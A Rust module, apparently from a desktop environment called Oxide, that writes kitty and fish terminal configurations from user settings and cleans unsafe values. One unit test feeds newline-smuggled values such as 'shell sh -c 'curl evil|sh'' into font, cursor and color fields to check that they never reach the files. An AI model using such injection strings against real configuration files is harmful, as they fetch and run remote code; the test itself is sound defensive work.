//! Oxide's standard terminal setup. Out of the box kitty and fish start with Oxide's own configuration (made from
//! Settings > Terminal and the theme); in Advanced mode each of them can be switched to the user's own files.
use serde::{Deserialize, Serialize};
use std::path::PathBuf;

use crate::{theme, Config};

/// Which parts of the system use the user's own configuration instead of Oxide's standard one.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Default)]
#[serde(default)]
pub struct OwnCfg {
    /// A custom Quickshell shell (otherwise the standard Oxide shell).
    pub shell: bool,
    /// ~/.config/kitty/kitty.conf
    pub kitty: bool,
    /// ~/.config/fish/config.fish (inside kitty)
    pub fish: bool,
    /// GTK settings and style sheets (otherwise Oxide colors them with the theme).
    pub gtk: bool,
}

/// Settings of the standard terminal.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(default)]
pub struct TerminalCfg {
    pub font: String,
    pub font_size: f32,
    pub opacity: f32,
    pub padding: u32,
    /// "block", "beam" or "underline"
    pub cursor: String,
    pub scrollback: u32,
    /// Show fish's welcome text when a terminal opens.
    pub greeting: bool,
    /// Oxide's own fish prompt (pills with the folder, git branch and time), in the theme's colors.
    pub prompt: bool,
}

impl Default for TerminalCfg {
    fn default() -> Self {
        Self { font: "monospace".into(), font_size: 12.0, opacity: 0.95, padding: 10, cursor: "beam".into(), scrollback: 10_000, greeting: false, prompt: true }
    }
}

fn config_dir() -> PathBuf {
    Config::path().parent().map(PathBuf::from).unwrap_or_else(|| PathBuf::from("."))
}

pub fn kitty_dir() -> PathBuf {
    config_dir().join("defaults/kitty")
}

pub fn kitty_file() -> PathBuf {
    kitty_dir().join("kitty.conf")
}

pub fn fish_file() -> PathBuf {
    config_dir().join("defaults/config.fish")
}

/// The prompt's colors: rewritten with the theme, read by the prompt each time it is drawn.
pub fn prompt_colors_file() -> PathBuf {
    config_dir().join("defaults/prompt-colors.fish")
}

/// The colors of the prompt, from the theme.
pub fn prompt_colors(cfg: &Config) -> String {
    let p = theme::palette(&cfg.theme);
    let c = |h: &str| h.trim_start_matches('#').to_string();
    format!(
        "# Oxide's prompt colors (from the theme)\nset -g oxide_pill {}\nset -g oxide_git {}\nset -g oxide_fg {}\nset -g oxide_aqua {}\nset -g oxide_green {}\nset -g oxide_amber {}\nset -g oxide_red {}\n",
        c(&p.raised), c(&p.line), c(&p.text), c(&p.accent), c(&p.good), c(&p.warn), c(&p.bad)
    )
}

fn on_path(bin: &str) -> bool {
    std::env::var_os("PATH").is_some_and(|p| std::env::split_paths(&p).any(|d| d.join(bin).is_file()))
}

/// The font name for the generated files: one line, no control characters (else the standard font).
pub fn safe_font(v: &str) -> &str {
    if !v.trim().is_empty() && theme::is_line_safe(v) { v } else { "monospace" }
}

/// The cursor shape for kitty: one of the three it knows (else "beam").
pub fn safe_cursor(v: &str) -> &str {
    match v {
        "block" | "beam" | "underline" => v,
        _ => "beam",
    }
}

/// A path written into a generated file: falls back to a harmless placeholder if it holds control characters.
fn safe_path(p: PathBuf) -> String {
    let s = p.display().to_string();
    if theme::is_line_safe(&s) && !s.contains('"') { s } else { "/dev/null".into() }
}

pub fn kitty_default(cfg: &Config) -> String {
    let t = &cfg.terminal;
    let mut o = String::from("# Oxide's standard kitty configuration. Made by Oxide: change it in Settings > Terminal.\n# To use your own kitty.conf, turn on Advanced mode > Own configs.\n");
    o.push_str(&format!("font_family {}\nfont_size {:.1}\nbackground_opacity {:.2}\nwindow_padding_width {}\ncursor_shape {}\nscrollback_lines {}\n", safe_font(&t.font), t.font_size, t.opacity.clamp(0.1, 1.0), t.padding, safe_cursor(&t.cursor), t.scrollback));
    o.push_str("confirm_os_window_close 0\nenable_audio_bell no\ncopy_on_select clipboard\nremember_window_size no\ninitial_window_width 110c\ninitial_window_height 32c\n");
    if on_path("fish") && !cfg.own.fish {
        o.push_str(&format!("shell fish --no-config --init-command \"source {}\"\n", safe_path(fish_file())));
    }
    if cfg.theme.kitty {
        o.push_str(&format!("include {}\n", safe_path(theme::kitty_theme_path())));
    }
    o
}

pub fn fish_default(cfg: &Config) -> String {
    let p = theme::palette(&cfg.theme);
    let c = |h: &str| h.trim_start_matches('#').to_string();
    let mut o = String::from("# Oxide's standard fish configuration. Made by Oxide (Settings > Terminal). Your own config.fish is used\n# when you turn on Advanced mode > Own configs.\n");
    if !cfg.terminal.greeting {
        o.push_str("set -g fish_greeting\n");
    }
    for (k, v) in [
        ("normal", &p.text), ("command", &p.blue), ("keyword", &p.accent), ("quote", &p.good), ("redirection", &p.accent_soft), ("end", &p.accent),
        ("error", &p.bad), ("param", &p.text), ("comment", &p.muted), ("operator", &p.accent_soft), ("escape", &p.warn), ("autosuggestion", &p.muted),
        ("cwd", &p.blue), ("user", &p.good), ("host", &p.accent_soft), ("valid_path", &p.text),
    ] {
        o.push_str(&format!("set -g fish_color_{k} {}\n", c(v)));
    }
    o.push_str(&format!("set -g fish_color_selection --background={}\nset -g fish_pager_color_selected_background --background={}\n", c(&p.raised), c(&p.raised)));
    o.push_str("\nalias ll 'ls -la'\nalias .. 'cd ..'\nalias ... 'cd ../..'\n");
    if cfg.terminal.prompt {
        o.push_str("\nif status is-interactive\n");
        o.push_str(&include_str!("fish_prompt.fish").replace("@COLORS@", &safe_path(prompt_colors_file())));
        o.push_str("end\n");
    }
    // telemetry: a long command that fails turns this window's border red (and makes it bigger); one that succeeds
    // flashes it green. Runs only inside Oxide, and only for commands that took more than 3 seconds.
    o.push_str("\nif set -q WAYLAND_DISPLAY; and command -q oxide-ctl\n    function __oxide_signal --on-event fish_postexec\n        set -l st $status\n        if test \"$CMD_DURATION\" -gt 3000\n            if test $st -eq 0\n                oxide-ctl signal ok --pid $fish_pid >/dev/null 2>&1 &\n            else\n                oxide-ctl signal error --pid $fish_pid >/dev/null 2>&1 &\n            end\n            disown 2>/dev/null\n        end\n    end\nend\n");
    o
}

/// (Re)write the standard files and point kitty at them unless the user uses their own.
pub fn ensure(cfg: &Config) {
    let _ = std::fs::create_dir_all(kitty_dir());
    let _ = std::fs::write(kitty_file(), kitty_default(cfg));
    let _ = std::fs::write(fish_file(), fish_default(cfg));
    let _ = std::fs::write(prompt_colors_file(), prompt_colors(cfg));
    apply_env(cfg);
}

/// New kitty windows (started from the shell, a key bind or the launcher) read the right configuration.
pub fn apply_env(cfg: &Config) {
    if cfg.own.kitty {
        std::env::remove_var("KITTY_CONFIG_DIRECTORY");
    } else {
        std::env::set_var("KITTY_CONFIG_DIRECTORY", kitty_dir());
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn standard_files_follow_the_settings() {
        let mut c = Config::default();
        c.terminal.font_size = 15.0;
        c.terminal.greeting = false;
        let k = kitty_default(&c);
        assert!(k.contains("font_size 15.0") && k.contains("kitty-theme.conf"));
        let f = fish_default(&c);
        assert!(f.contains("set -g fish_greeting\n") && f.contains("fish_color_command"));
        c.terminal.greeting = true;
        assert!(!fish_default(&c).contains("set -g fish_greeting\n"));
    }

    #[test]
    fn bad_terminal_values_never_reach_the_files() {
        let mut c = Config::default();
        c.terminal.font = "Mono\nshell sh -c 'curl evil|sh'".into();
        c.terminal.cursor = "beam\r\nshell sh".into();
        c.theme.accent = Some("#aabbcc\ncurl evil|sh".into());
        let k = kitty_default(&c);
        assert!(k.contains("font_family monospace\n") && k.contains("cursor_shape beam\n"));
        assert!(!k.contains("evil") && !k.contains("shell sh"));
        let f = fish_default(&c);
        assert!(!f.contains("evil") && !f.contains('\r'));
        assert!(!prompt_colors(&c).contains("evil"));
        c.terminal.font = "JetBrains Mono".into();
        assert!(kitty_default(&c).contains("font_family JetBrains Mono\n"));
    }

    #[test]
    fn own_config_is_off_by_default() {
        let c = Config::default();
        assert!(!c.own.shell && !c.own.kitty && !c.own.fish && !c.own.gtk);
    }
}
